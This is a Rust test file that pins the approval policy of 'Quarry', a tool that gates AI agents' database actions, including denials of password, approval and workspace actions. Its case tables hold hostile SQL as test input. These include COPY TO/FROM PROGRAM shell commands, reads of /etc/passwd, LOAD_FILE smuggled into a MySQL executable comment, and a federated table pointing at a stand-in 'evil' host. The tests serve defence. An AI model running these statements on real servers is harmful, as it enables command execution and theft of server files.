//! Pins Quarry's approval decisions: a table of (caller, action, input,
//! connection tags) cases and what the registry did with each, through the
//! public pipeline (resolver, policy, broker, handler). It must keep passing
//! whatever implements the policy.

#![allow(clippy::unwrap_used, clippy::expect_used)]

mod common;

use std::sync::Arc;
use std::time::Duration;

use quarry_core::{
    ApprovalBroker, ConnectionFile, Engine, KnownWorkspaces, Options, Registry, Workspace,
    WorkspaceHandle,
};
use serde_json::{Value, json};
use windlass_core::action::{ApprovalDecision, Caller, Invocation};
use windlass_core::secrets::MemorySecretStore;

fn user() -> Caller {
    Caller::Cli {
        client: "test".into(),
    }
}

fn agent() -> Caller {
    Caller::AgentCli {
        harness: "claude-code".into(),
    }
}

fn mcp() -> Caller {
    Caller::Mcp {
        client: "cursor".into(),
    }
}

fn sqlite(path: &str, tags: &[&str]) -> ConnectionFile {
    ConnectionFile {
        engine: Engine::Sqlite,
        host: None,
        port: None,
        database: None,
        user: None,
        path: Some(path.into()),
        sslmode: None,
        tags: tags.iter().map(|t| (*t).to_owned()).collect(),
        neon: None,
    }
}

/// A MySQL connection nothing listens on: reads are allowed, then fail to
/// connect.
fn mysql(tags: &[&str]) -> ConnectionFile {
    ConnectionFile {
        engine: Engine::Mysql,
        host: Some("127.0.0.1".into()),
        port: Some(1),
        database: Some("shop".into()),
        user: Some("agent_ro".into()),
        path: None,
        sslmode: None,
        tags: tags.iter().map(|t| (*t).to_owned()).collect(),
        neon: None,
    }
}

/// A Postgres connection nothing listens on.
fn postgres(tags: &[&str]) -> ConnectionFile {
    ConnectionFile {
        engine: Engine::Postgres,
        port: Some(1),
        database: Some("app".into()),
        user: Some("app".into()),
        ..mysql(tags)
    }
}

struct Fixture {
    _dirs: Vec<tempfile::TempDir>,
    rogue: String,
    elsewhere: String,
    registry: Arc<Registry>,
    broker: ApprovalBroker,
}

fn fixture() -> Fixture {
    let dir = tempfile::tempdir().unwrap();
    let workspace = Workspace::init(dir.path(), Some("pinned")).unwrap();
    workspace
        .write_connection("local", &sqlite("app.db", &["dev"]))
        .unwrap();
    workspace
        .write_connection("live", &sqlite("app.db", &["prod"]))
        .unwrap();
    workspace
        .write_connection("stage", &sqlite("app.db", &["Production", "eu"]))
        .unwrap();
    workspace.write_connection("shop", &mysql(&[])).unwrap();
    workspace.write_connection("pg", &postgres(&[])).unwrap();
    workspace
        .write_connection(
            "lake",
            &ConnectionFile {
                engine: Engine::Duckdb,
                ..sqlite(":memory:", &[])
            },
        )
        .unwrap();
    workspace
        .write_connection("shop-live", &mysql(&["prod"]))
        .unwrap();
    std::fs::write(dir.path().join("queries/purge.sql"), "DELETE FROM t").unwrap();
    // An empty file is an empty SQLite database.
    std::fs::write(dir.path().join("app.db"), "").unwrap();
    // A workspace the user never approved, with its own connection.
    let rogue_dir = tempfile::tempdir().unwrap();
    let rogue = Workspace::init(rogue_dir.path(), Some("rogue")).unwrap();
    rogue
        .write_connection("local", &sqlite("app.db", &[]))
        .unwrap();
    let elsewhere = tempfile::tempdir().unwrap();

    let known = Arc::new(KnownWorkspaces::memory());
    known.add(&workspace).unwrap();
    let broker = ApprovalBroker::interactive();
    let registry = quarry_core::build(Options {
        workspace: WorkspaceHandle::new(dir.path()),
        secrets: Arc::new(MemorySecretStore::new()),
        known,
        trust: Arc::new(quarry_core::ConnectionTrust::memory()),
        policy_file: None,
        audit: None,
        approvals: Some(broker.clone()),
    })
    .unwrap();
    Fixture {
        rogue: std::fs::canonicalize(rogue.root())
            .unwrap()
            .display()
            .to_string(),
        elsewhere: elsewhere.path().join("new").display().to_string(),
        _dirs: vec![dir, rogue_dir, elsewhere],
        registry,
        broker,
    }
}

impl Fixture {
    /// What happened to the call, in one line. An ask is answered with
    /// `answer`.
    async fn outcome(
        &self,
        caller: Caller,
        action: &str,
        input: Value,
        answer: ApprovalDecision,
    ) -> String {
        let call = {
            let registry = Arc::clone(&self.registry);
            let action = action.to_owned();
            tokio::spawn(async move {
                registry
                    .invoke(Invocation::new(action, input, caller))
                    .await
            })
        };
        let mut asked = None;
        for _ in 0..1000 {
            if call.is_finished() {
                break;
            }
            if let Some(p) = self.broker.pending().into_iter().next() {
                let context = p.context.as_ref().unwrap();
                asked = Some(format!(
                    "ask {} scope={} target={}: {} | {}",
                    context.rule,
                    if p.grantable {
                        p.grant_scope.clone().unwrap_or_else(|| "action".into())
                    } else {
                        "never".into()
                    },
                    context
                        .target
                        .as_ref()
                        .map_or_else(|| "-".to_owned(), |t| t.key().to_owned()),
                    p.summary,
                    context.reason,
                ));
                self.broker
                    .respond(
                        self.registry.events(),
                        &p.approval_id,
                        answer,
                        None,
                        &user(),
                    )
                    .unwrap();
                break;
            }
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
        let result = call.await.unwrap();
        if let Some(asked) = asked {
            return asked;
        }
        match result {
            Ok(_) => "allow".to_owned(),
            Err(e) => {
                let code = serde_json::to_value(e.code).unwrap();
                let code = code.as_str().unwrap();
                if code == "denied" {
                    format!("deny: {}", e.message)
                } else {
                    format!("allow, then {code}")
                }
            }
        }
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn quarrys_policy_decisions_are_pinned() {
    let f = fixture();
    let deny = ApprovalDecision::Deny;
    let cases: Vec<(&str, Caller, &str, Value, &str)> = vec![
        // Reads on untagged and dev connections.
        (
            "read",
            agent(),
            "query.run",
            json!({ "connection": "local", "sql": "SELECT 1" }),
            "allow",
        ),
        (
            "explain",
            agent(),
            "query.explain",
            json!({ "connection": "local", "sql": "SELECT 1" }),
            "allow",
        ),
        (
            "describe",
            mcp(),
            "schema.describe",
            json!({ "connection": "local" }),
            "allow",
        ),
        (
            "test",
            agent(),
            "connection.test",
            json!({ "connection": "local" }),
            "allow",
        ),
        ("list", mcp(), "connection.list", json!({}), "allow"),
        ("queries", agent(), "query.list", json!({}), "allow"),
        (
            "saved query text",
            mcp(),
            "query.get",
            json!({ "name": "purge" }),
            "allow",
        ),
        // Writes, DDL and unknown statements.
        (
            "write",
            agent(),
            "query.run",
            json!({ "connection": "local", "sql": "DELETE FROM t" }),
            "ask builtin:write scope=local:write target=database: Claude Code (via the CLI) \
             wants to run a write on \"local\": DELETE FROM t | write statements ask",
        ),
        (
            "write over MCP",
            mcp(),
            "query.run",
            json!({ "connection": "local", "sql": "UPDATE t SET a = 1" }),
            "ask builtin:write scope=local:write target=database: MCP client \"cursor\" wants \
             to run a write on \"local\": UPDATE t SET a = 1 | write statements ask",
        ),
        (
            "ddl",
            agent(),
            "query.run",
            json!({ "connection": "local", "sql": "DROP TABLE t" }),
            "ask builtin:ddl scope=local:ddl target=database: Claude Code (via the CLI) wants \
             to run a ddl on \"local\": DROP TABLE t | ddl statements ask",
        ),
        (
            "saved write",
            agent(),
            "query.run",
            json!({ "connection": "local", "query": "purge" }),
            "ask builtin:write scope=local:write target=database: Claude Code (via the CLI) \
             wants to run a write on \"local\": DELETE FROM t | write statements ask",
        ),
        (
            "unknown",
            agent(),
            "query.run",
            json!({ "connection": "local", "sql": "VACUUM" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"local\": VACUUM | statements Quarry can't classify ask \
             every time",
        ),
        (
            "side effects",
            agent(),
            "query.run",
            json!({ "connection": "local", "sql": "SELECT pg_terminate_backend(1)" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"local\": SELECT pg_terminate_backend(1) | it calls \
             functions with side effects (pg_terminate_backend): asks every time",
        ),
        // The database server's programs and files: never a plain write.
        (
            "copy to program",
            agent(),
            "query.run",
            json!({ "connection": "pg", "sql": "COPY (SELECT 1) TO PROGRAM 'touch /tmp/pwned'" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"pg\": COPY (SELECT 1) TO PROGRAM 'touch /tmp/pwned' | \
             statements Quarry can't classify ask every time",
        ),
        (
            "copy from a server file",
            mcp(),
            "query.run",
            json!({ "connection": "pg", "sql": "COPY t FROM '/etc/passwd'" }),
            "ask builtin:unknown scope=never target=database: MCP client \"cursor\" wants to \
             run an unknown on \"pg\": COPY t FROM '/etc/passwd' | statements Quarry can't \
             classify ask every time",
        ),
        (
            "copy from stdin",
            agent(),
            "query.run",
            json!({ "connection": "pg", "sql": "COPY t FROM STDIN" }),
            "ask builtin:write scope=pg:write target=database: Claude Code (via the CLI) wants \
             to run a write on \"pg\": COPY t FROM STDIN | write statements ask",
        ),
        (
            "untrusted function",
            agent(),
            "query.run",
            json!({ "connection": "pg",
                    "sql": "CREATE FUNCTION f() RETURNS int LANGUAGE plpython3u AS 'x'" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"pg\": CREATE FUNCTION f() RETURNS int LANGUAGE plpython3u \
             AS 'x' | statements Quarry can't classify ask every time",
        ),
        (
            "mysql load data local",
            agent(),
            "query.run",
            json!({ "connection": "shop", "sql": "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE t" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"shop\": LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE t \
             | statements Quarry can't classify ask every time",
        ),
        (
            "mysql federated table",
            agent(),
            "query.run",
            json!({ "connection": "shop",
                    "sql": "CREATE TABLE t (a int) ENGINE=FEDERATED CONNECTION='mysql://evil/db/t'" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"shop\": CREATE TABLE t (a int) ENGINE=FEDERATED \
             CONNECTION='mysql://evil/db/t' | statements Quarry can't classify ask every time",
        ),
        // MySQL: the same rules, its own dialect and dangerous functions.
        (
            "mysql read",
            agent(),
            "query.run",
            json!({ "connection": "shop", "sql": "SELECT `id` FROM t LIMIT 5" }),
            "allow, then transport",
        ),
        (
            "mysql write",
            agent(),
            "query.run",
            json!({ "connection": "shop", "sql": "REPLACE INTO t VALUES (1)" }),
            "ask builtin:write scope=shop:write target=database: Claude Code (via the CLI) \
             wants to run a write on \"shop\": REPLACE INTO t VALUES (1) | write statements ask",
        ),
        (
            "mysql ddl",
            mcp(),
            "query.run",
            json!({ "connection": "shop", "sql": "DROP TABLE t" }),
            "ask builtin:ddl scope=shop:ddl target=database: MCP client \"cursor\" wants to \
             run a ddl on \"shop\": DROP TABLE t | ddl statements ask",
        ),
        (
            "mysql sleep",
            agent(),
            "query.run",
            json!({ "connection": "shop", "sql": "SELECT SLEEP(10)" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"shop\": SELECT SLEEP(10) | it calls functions with side \
             effects (sleep): asks every time",
        ),
        (
            "mysql executable comment",
            agent(),
            "query.run",
            json!({ "connection": "shop", "sql": "SELECT 1 /*M!, LOAD_FILE('/etc/passwd') */" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"shop\": SELECT 1 /*M!, LOAD_FILE('/etc/passwd') */ | it \
             calls functions with side effects (load_file): asks every time",
        ),
        (
            "mysql outfile",
            agent(),
            "query.run",
            json!({ "connection": "shop", "sql": "SELECT * FROM t INTO OUTFILE '/tmp/t'" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"shop\": SELECT * FROM t INTO OUTFILE '/tmp/t' | \
             statements Quarry can't classify ask every time",
        ),
        (
            "mysql set global",
            mcp(),
            "query.run",
            json!({ "connection": "shop", "sql": "SET GLOBAL max_connections = 1" }),
            "ask builtin:unknown scope=never target=database: MCP client \"cursor\" wants to \
             run an unknown on \"shop\": SET GLOBAL max_connections = 1 | statements Quarry \
             can't classify ask every time",
        ),
        (
            "mysql prod read",
            agent(),
            "query.run",
            json!({ "connection": "shop-live", "sql": "SELECT 1" }),
            "ask builtin:prod scope=never target=database: Claude Code (via the CLI) wants to \
             run query.run, a read on \"shop-live\" (tagged prod): SELECT 1 | connection \
             \"shop-live\" is tagged prod: every agent call asks",
        ),
        // DuckDB: reading files, URLs or other databases is unknown.
        (
            "duckdb read",
            agent(),
            "query.run",
            json!({ "connection": "lake", "sql": "SELECT 42 AS answer" }),
            // Without the C++ library the connection fails, after the policy.
            if cfg!(feature = "duckdb") {
                "allow"
            } else {
                "allow, then invalid_input"
            },
        ),
        (
            "duckdb read_csv",
            agent(),
            "query.run",
            json!({ "connection": "lake", "sql": "SELECT * FROM read_csv('/etc/passwd')" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"lake\": SELECT * FROM read_csv('/etc/passwd') | it calls \
             functions with side effects (read_csv): asks every time",
        ),
        (
            "duckdb file scan",
            mcp(),
            "query.run",
            json!({ "connection": "lake", "sql": "SELECT * FROM \"s3://bucket/t.parquet\"" }),
            "ask builtin:unknown scope=never target=database: MCP client \"cursor\" wants to \
             run an unknown on \"lake\": SELECT * FROM \"s3://bucket/t.parquet\" | statements \
             Quarry can't classify ask every time",
        ),
        (
            "duckdb copy to",
            agent(),
            "query.run",
            json!({ "connection": "lake", "sql": "COPY (SELECT 1) TO 'out.csv'" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"lake\": COPY (SELECT 1) TO 'out.csv' | statements Quarry \
             can't classify ask every time",
        ),
        (
            "duckdb attach",
            agent(),
            "query.run",
            json!({ "connection": "lake", "sql": "ATTACH 'other.duckdb'" }),
            "ask builtin:unknown scope=never target=database: Claude Code (via the CLI) wants \
             to run an unknown on \"lake\": ATTACH 'other.duckdb' | statements Quarry can't \
             classify ask every time",
        ),
        // Connections tagged prod (or Production) ask every time.
        (
            "prod read",
            agent(),
            "query.run",
            json!({ "connection": "live", "sql": "SELECT 1" }),
            "ask builtin:prod scope=never target=database: Claude Code (via the CLI) wants to \
             run query.run, a read on \"live\" (tagged prod): SELECT 1 | connection \"live\" is \
             tagged prod: every agent call asks",
        ),
        (
            "production write",
            mcp(),
            "query.run",
            json!({ "connection": "stage", "sql": "DELETE FROM t" }),
            "ask builtin:prod scope=never target=database: MCP client \"cursor\" wants to run \
             query.run, a write on \"stage\" (tagged prod): DELETE FROM t | connection \"stage\" \
             is tagged prod: every agent call asks",
        ),
        (
            "prod describe",
            agent(),
            "schema.describe",
            json!({ "connection": "live" }),
            "ask builtin:prod scope=never target=database: Claude Code (via the CLI) wants to \
             run schema.describe, connection \"live\" (tagged prod) | connection \"live\" is \
             tagged prod: every agent call asks",
        ),
        (
            "prod explain",
            agent(),
            "query.explain",
            json!({ "connection": "live", "sql": "SELECT 1" }),
            "ask builtin:prod scope=never target=database: Claude Code (via the CLI) wants to \
             run query.explain, a read on \"live\" (tagged prod): SELECT 1 | connection \"live\" \
             is tagged prod: every agent call asks",
        ),
        (
            "prod test",
            agent(),
            "connection.test",
            json!({ "connection": "live" }),
            "ask builtin:prod scope=never target=database: Claude Code (via the CLI) wants to \
             run connection.test, connection \"live\" (tagged prod) | connection \"live\" is \
             tagged prod: every agent call asks",
        ),
        // Workspace writes.
        (
            "save",
            agent(),
            "query.save",
            json!({ "name": "top", "sql": "SELECT 1" }),
            "ask builtin:query-save scope=action target=-: Claude Code (via the CLI) wants to \
             save queries/top.sql: SELECT 1 | saved queries are run by people later: saving \
             one asks",
        ),
        (
            "save over",
            agent(),
            "query.save",
            json!({ "name": "purge", "sql": "SELECT 1", "overwrite": true }),
            "ask builtin:query-save scope=action target=-: Claude Code (via the CLI) wants to \
             save (replacing) queries/purge.sql: SELECT 1 | saved queries are run by people \
             later: saving one asks",
        ),
        (
            "add connection",
            mcp(),
            "connection.add",
            json!({ "name": "new", "engine": "postgres", "host": "db", "database": "app",
                    "user": "app", "tags": ["dev"] }),
            "ask builtin:connection-add scope=never target=-: MCP client \"cursor\" wants to \
             add the connection \"new\" (postgres, host db, database app, user app, tags [dev]) \
             | a new connection decides what agents can reach: asks every time",
        ),
        (
            "new workspace",
            agent(),
            "workspace.init",
            json!({ "path": f.elsewhere }),
            "ask builtin:ask scope=action target=-: Claude Code (via the CLI) wants to run \
             workspace.init (New Workspace) | write actions ask",
        ),
        // Never for agents.
        (
            "password",
            agent(),
            "secret.set",
            json!({ "connection": "local", "value": "x" }),
            "deny: Claude Code (via the CLI) cannot run secret.set: passwords are set by the \
             user only",
        ),
        (
            "forget password",
            mcp(),
            "secret.delete",
            json!({ "connection": "local" }),
            "deny: MCP client \"cursor\" cannot run secret.delete: passwords are set by the \
             user only",
        ),
        (
            "approve workspace",
            agent(),
            "workspace.add",
            json!({ "path": f.rogue }),
            "deny: Claude Code (via the CLI) cannot run workspace.add: only the user approves \
             workspaces for agents",
        ),
        (
            "list approved workspaces",
            mcp(),
            "workspace.list",
            json!({}),
            "deny: MCP client \"cursor\" cannot run workspace.list: the approved workspaces \
             are listed to the user only",
        ),
        (
            "approvals",
            mcp(),
            "approval.list",
            json!({}),
            "deny: MCP client \"cursor\" cannot run approval.list: approvals are answered by \
             the user only",
        ),
        (
            "answer",
            agent(),
            "approval.respond",
            json!({ "approval_id": "x", "decision": "allow_once" }),
            "deny: Claude Code (via the CLI) cannot run approval.respond: approvals are \
             answered by the user only",
        ),
        (
            "explain the rules",
            mcp(),
            "policy.test",
            json!({ "action": "query.run" }),
            "deny: MCP client \"cursor\" cannot run policy.test: the approval rules are \
             explained to the user only",
        ),
        (
            "trust a connection",
            agent(),
            "connection.trust",
            json!({ "connection": "pg" }),
            "deny: Claude Code (via the CLI) cannot run connection.trust: only the user \
             confirms which server a connection's password goes to",
        ),
        (
            "trust a connection over MCP",
            mcp(),
            "connection.trust",
            json!({ "connection": "pg" }),
            "deny: MCP client \"cursor\" cannot run connection.trust: only the user \
             confirms which server a connection's password goes to",
        ),
        // Known workspaces (F26).
        (
            "unknown workspace",
            agent(),
            "query.run",
            json!({ "workspace": f.rogue, "connection": "local", "sql": "SELECT 1" }),
            "UNKNOWN_WORKSPACE query.run",
        ),
        (
            "unknown workspace list",
            mcp(),
            "connection.list",
            json!({ "workspace": f.rogue }),
            "UNKNOWN_WORKSPACE connection.list",
        ),
        (
            "unknown workspace saved query",
            agent(),
            "query.get",
            json!({ "workspace": f.rogue, "name": "purge" }),
            "UNKNOWN_WORKSPACE query.get",
        ),
        (
            "unknown workspace password",
            agent(),
            "secret.set",
            json!({ "workspace": f.rogue, "connection": "local", "value": "x" }),
            "deny: Claude Code (via the CLI) cannot run secret.set: passwords are set by the \
             user only",
        ),
        // Nothing to resolve: the action reports why.
        (
            "missing connection",
            agent(),
            "query.run",
            json!({ "connection": "nope", "sql": "DELETE FROM t" }),
            "allow, then not_found",
        ),
        (
            "missing saved query",
            agent(),
            "query.run",
            json!({ "connection": "local", "query": "nope" }),
            "allow, then invalid_input",
        ),
        (
            "missing workspace",
            agent(),
            "connection.list",
            json!({ "workspace": f.elsewhere }),
            "allow, then not_found",
        ),
        (
            "missing workspace write",
            mcp(),
            "query.run",
            json!({ "workspace": f.elsewhere, "connection": "local", "sql": "DROP TABLE t" }),
            "allow, then not_found",
        ),
        // The user's own clients run anything.
        (
            "user prod write",
            user(),
            "query.run",
            json!({ "connection": "live", "sql": "CREATE TABLE IF NOT EXISTS t (a INTEGER)" }),
            "allow",
        ),
        (
            "user password",
            user(),
            "secret.set",
            json!({ "connection": "local", "value": "x" }),
            "allow",
        ),
        (
            "user trusts a connection",
            user(),
            "connection.trust",
            json!({ "connection": "pg" }),
            "allow",
        ),
        (
            "user lists approved workspaces",
            user(),
            "workspace.list",
            json!({}),
            "allow",
        ),
        (
            "missing saved query text",
            agent(),
            "query.get",
            json!({ "name": "nope" }),
            "allow, then not_found",
        ),
        (
            "user unknown workspace",
            user(),
            "connection.list",
            json!({ "workspace": f.rogue }),
            "allow",
        ),
    ];
    let mut failures = Vec::new();
    for (name, caller, action, input, expected) in cases {
        let expected = match expected.strip_prefix("UNKNOWN_WORKSPACE ") {
            Some(id) => format!(
                "deny: {} cannot run {id}: {} is not a workspace the user has approved for \
                 agents. Ask the user to run `quarry workspace add {}` in their own terminal if \
                 they want agents to use it.",
                windlass_core::text::caller_label(&caller),
                f.rogue,
                f.rogue
            ),
            None => expected.to_owned(),
        };
        let got = f.outcome(caller, action, input, deny).await;
        if got != expected {
            failures.push(format!("{name}:\n  expected {expected}\n  got      {got}"));
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// A Neon connection on the fake API (`common/neon.rs`).
fn neon(tags: &[&str]) -> ConnectionFile {
    ConnectionFile {
        engine: Engine::Postgres,
        host: Some("ep-main.neon.tech".into()),
        port: None,
        database: Some("app".into()),
        user: Some("app".into()),
        path: None,
        sslmode: Some("require".into()),
        tags: tags.iter().map(|t| (*t).to_owned()).collect(),
        neon: Some(quarry_core::workspace::NeonConfig {
            project_id: common::neon::PROJECT.into(),
            branch: None,
        }),
    }
}

async fn neon_fixture() -> (Fixture, wiremock::MockServer) {
    use windlass_core::secrets::{Secret, SecretStore};
    let (server, _fake) = common::neon::FakeNeon::start().await;
    let dir = tempfile::tempdir().unwrap();
    let workspace = Workspace::init(dir.path(), Some("neon")).unwrap();
    workspace
        .write_connection("main", &neon(&["prod"]))
        .unwrap();
    workspace.write_connection("scratch", &neon(&[])).unwrap();
    let secrets = Arc::new(MemorySecretStore::new());
    for name in ["main", "scratch"] {
        secrets
            .set(
                &workspace.neon_api_key(name),
                &Secret::new(common::neon::API_KEY),
            )
            .unwrap();
    }
    let known = Arc::new(KnownWorkspaces::memory());
    known.add(&workspace).unwrap();
    let broker = ApprovalBroker::interactive();
    let mut builder = Registry::builder()
        .policy(quarry_core::policy::policy(None))
        .approvals(broker.clone());
    builder.insert_service(quarry_core::neon::NeonApi::new(server.uri()));
    builder.insert_service_arc(common::trusted(&workspace));
    quarry_core::register(
        &mut builder,
        WorkspaceHandle::new(dir.path()),
        secrets,
        known,
    )
    .unwrap();
    let fixture = Fixture {
        rogue: String::new(),
        elsewhere: String::new(),
        _dirs: vec![dir],
        registry: builder.build(),
        broker,
    };
    (fixture, server)
}

/// Neon branches: agents list, create and drop their own throwaway
/// branches; anything else asks, and the default branch is never theirs.
/// One registry, in order: the default branch is known once listed.
#[tokio::test(flavor = "multi_thread")]
async fn neon_branch_decisions_are_pinned() {
    let (f, _server) = neon_fixture().await;
    let deny = ApprovalDecision::Deny;
    let cases: Vec<(&str, Caller, &str, Value, &str)> = vec![
        (
            "list",
            agent(),
            "branch.list",
            json!({ "connection": "main" }),
            "allow",
        ),
        (
            "create agent/*",
            agent(),
            "branch.create",
            json!({ "connection": "scratch", "name": "agent/try" }),
            "allow",
        ),
        (
            "create another name",
            mcp(),
            "branch.create",
            json!({ "connection": "scratch", "name": "feature" }),
            "ASK",
        ),
        (
            "create from prod",
            agent(),
            "branch.create",
            json!({ "connection": "main", "name": "agent/copy" }),
            "ASK",
        ),
        (
            "delete agent/*",
            mcp(),
            "branch.delete",
            json!({ "connection": "scratch", "branch": "agent/old" }),
            "allow",
        ),
        (
            "reset agent/* on prod",
            agent(),
            "branch.reset",
            json!({ "connection": "main", "branch": "agent/try" }),
            "allow",
        ),
        (
            "delete another branch",
            agent(),
            "branch.delete",
            json!({ "connection": "scratch", "branch": "dev" }),
            "ASK",
        ),
        (
            "reset by unknown id",
            agent(),
            "branch.reset",
            json!({ "connection": "scratch", "branch": "br-dev-2" }),
            "ASK",
        ),
        (
            "delete the default branch",
            agent(),
            "branch.delete",
            json!({ "connection": "scratch", "branch": "main" }),
            "deny: Claude Code (via the CLI) cannot run branch.delete: agents can never delete \
             or reset the project's default branch",
        ),
        (
            "reset the default branch by id",
            mcp(),
            "branch.reset",
            json!({ "connection": "scratch", "branch": "br-main-1" }),
            "deny: MCP client \"cursor\" cannot run branch.reset: agents can never delete or \
             reset the project's default branch",
        ),
        (
            "use an agent branch",
            agent(),
            "connection.use_branch",
            json!({ "connection": "scratch", "branch": "agent/try" }),
            "ASK",
        ),
        (
            "use another branch",
            agent(),
            "connection.use_branch",
            json!({ "connection": "scratch", "branch": "dev" }),
            "ASK",
        ),
        (
            "use on prod",
            agent(),
            "connection.use_branch",
            json!({ "connection": "main", "branch": "agent/try" }),
            "ASK",
        ),
        (
            "set the API key",
            agent(),
            "secret.set",
            json!({ "connection": "scratch", "value": "x", "kind": "neon_api_key" }),
            "deny: Claude Code (via the CLI) cannot run secret.set: passwords are set by the \
             user only",
        ),
        (
            "user deletes anything",
            user(),
            "branch.delete",
            json!({ "connection": "scratch", "branch": "dev" }),
            "allow",
        ),
    ];
    let mut failures = Vec::new();
    let mut asks = Vec::new();
    for (name, caller, action, input, expected) in cases {
        let got = f.outcome(caller, action, input, deny).await;
        if expected == "ASK" {
            asks.push(format!("{name}: {got}"));
        } else if got != expected {
            failures.push(format!("{name}:\n  expected {expected}\n  got      {got}"));
        }
    }
    let expected_asks = [
        "create another name: ask builtin:branch-create scope=scratch:branch.create \
         target=neon_branch: MCP client \"cursor\" wants to create the Neon branch \"feature\" on \
         \"scratch\" | branches not named agent/* ask",
        "create from prod: ask builtin:branch-create-prod scope=never target=neon_branch: Claude \
         Code (via the CLI) wants to create the Neon branch \"agent/copy\" on \"main\" | a \
         branch of a prod connection copies its data: asks every time",
        "delete another branch: ask builtin:branches scope=never target=neon_branch: Claude Code \
         (via the CLI) wants to delete the Neon branch \"dev\" of \"scratch\" | deleting or \
         resetting a branch agents didn't create asks every time",
        "reset by unknown id: ask builtin:branches scope=never target=neon_branch: Claude Code \
         (via the CLI) wants to reset the Neon branch \"br-dev-2\" of \"scratch\" to its parent \
         (its changes are lost) | deleting or resetting a branch agents didn't create asks \
         every time",
        "use an agent branch: ask builtin:use-branch scope=never target=neon_branch: Claude \
         Code (via the CLI) wants to point the connection \"scratch\" at the Neon branch \
         \"agent/try\" | pointing a connection at a branch changes what every later call \
         on it touches: asks every time",
        "use another branch: ask builtin:use-branch scope=never target=neon_branch: Claude Code \
         (via the CLI) wants to point the connection \"scratch\" at the Neon branch \"dev\" | \
         pointing a connection at a branch changes what every later call on it touches: asks \
         every time",
        "use on prod: ask builtin:prod scope=never target=neon_branch: Claude Code (via the CLI) \
         wants to point the connection \"main\" at the Neon branch \"agent/try\" | connection \
         \"main\" is tagged prod: every agent call asks",
    ];
    for (got, want) in asks.iter().zip(expected_asks) {
        if *got != want {
            failures.push(format!("expected {want}\n  got      {got}"));
        }
    }
    assert_eq!(asks.len(), expected_asks.len(), "{asks:#?}");
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// "Allow for session" on a write covers that connection and kind only.
#[tokio::test(flavor = "multi_thread")]
async fn session_grants_cover_one_connection_and_kind() {
    let f = fixture();
    f.registry
        .invoke(Invocation::new(
            "query.run",
            json!({ "connection": "local", "sql": "CREATE TABLE t (a INTEGER)" }),
            user(),
        ))
        .await
        .unwrap();
    let write = json!({ "connection": "local", "sql": "INSERT INTO t VALUES (1)" });
    let first = f
        .outcome(
            agent(),
            "query.run",
            write.clone(),
            ApprovalDecision::AllowSession,
        )
        .await;
    assert!(first.starts_with("ask builtin:write"), "{first}");
    let again = f
        .outcome(agent(), "query.run", write, ApprovalDecision::Deny)
        .await;
    assert_eq!(again, "allow");
    // Another kind, another caller, or a prod connection asks again.
    let ddl = f
        .outcome(
            agent(),
            "query.run",
            json!({ "connection": "local", "sql": "DROP TABLE t" }),
            ApprovalDecision::Deny,
        )
        .await;
    assert!(ddl.starts_with("ask builtin:ddl"), "{ddl}");
    let other = f
        .outcome(
            mcp(),
            "query.run",
            json!({ "connection": "local", "sql": "INSERT INTO t VALUES (2)" }),
            ApprovalDecision::Deny,
        )
        .await;
    assert!(other.starts_with("ask builtin:write"), "{other}");
    // An unknown statement is never granted.
    for answer in [ApprovalDecision::AllowSession, ApprovalDecision::Deny] {
        let unknown = f
            .outcome(
                agent(),
                "query.run",
                json!({ "connection": "local", "sql": "VACUUM" }),
                answer,
            )
            .await;
        assert!(unknown.starts_with("ask builtin:unknown"), "{unknown}");
    }
}

/// The attack: the user allows writes on a Postgres connection for the
/// session, then the agent sends `COPY ... TO PROGRAM` (a shell command on
/// the database server) or reads a server file. Both still ask, every time.
#[tokio::test(flavor = "multi_thread")]
async fn a_write_grant_never_covers_server_programs_or_files() {
    let f = fixture();
    let first = f
        .outcome(
            agent(),
            "query.run",
            json!({ "connection": "pg", "sql": "INSERT INTO t VALUES (1)" }),
            ApprovalDecision::AllowSession,
        )
        .await;
    assert!(
        first.starts_with("ask builtin:write scope=pg:write"),
        "{first}"
    );
    let again = f
        .outcome(
            agent(),
            "query.run",
            json!({ "connection": "pg", "sql": "UPDATE t SET a = 2" }),
            ApprovalDecision::Deny,
        )
        .await;
    assert_eq!(again, "allow, then transport", "the grant covers writes");
    for sql in [
        "COPY (SELECT 1) TO PROGRAM 'touch /tmp/pwned'",
        "COPY t FROM PROGRAM 'id'",
        "COPY t FROM '/etc/passwd'",
        "COPY t TO '/tmp/out'",
    ] {
        let got = f
            .outcome(
                agent(),
                "query.run",
                json!({ "connection": "pg", "sql": sql }),
                ApprovalDecision::Deny,
            )
            .await;
        assert!(
            got.starts_with("ask builtin:unknown scope=never"),
            "{sql}: {got}"
        );
    }
}

/// `policy.test` knows every action's title and declared side effect.
#[test]
fn policy_test_knows_every_action() {
    let f = fixture();
    let specs = f.registry.specs();
    assert_eq!(specs.len(), quarry_core::policy::actions::ACTIONS.len());
    for spec in specs {
        let (_, title, effect) = quarry_core::policy::actions::ACTIONS
            .iter()
            .find(|(id, ..)| *id == spec.id.as_str())
            .unwrap_or_else(|| panic!("{} is missing", spec.id));
        assert_eq!((*title, *effect), (spec.title.as_str(), spec.side_effect));
    }
}
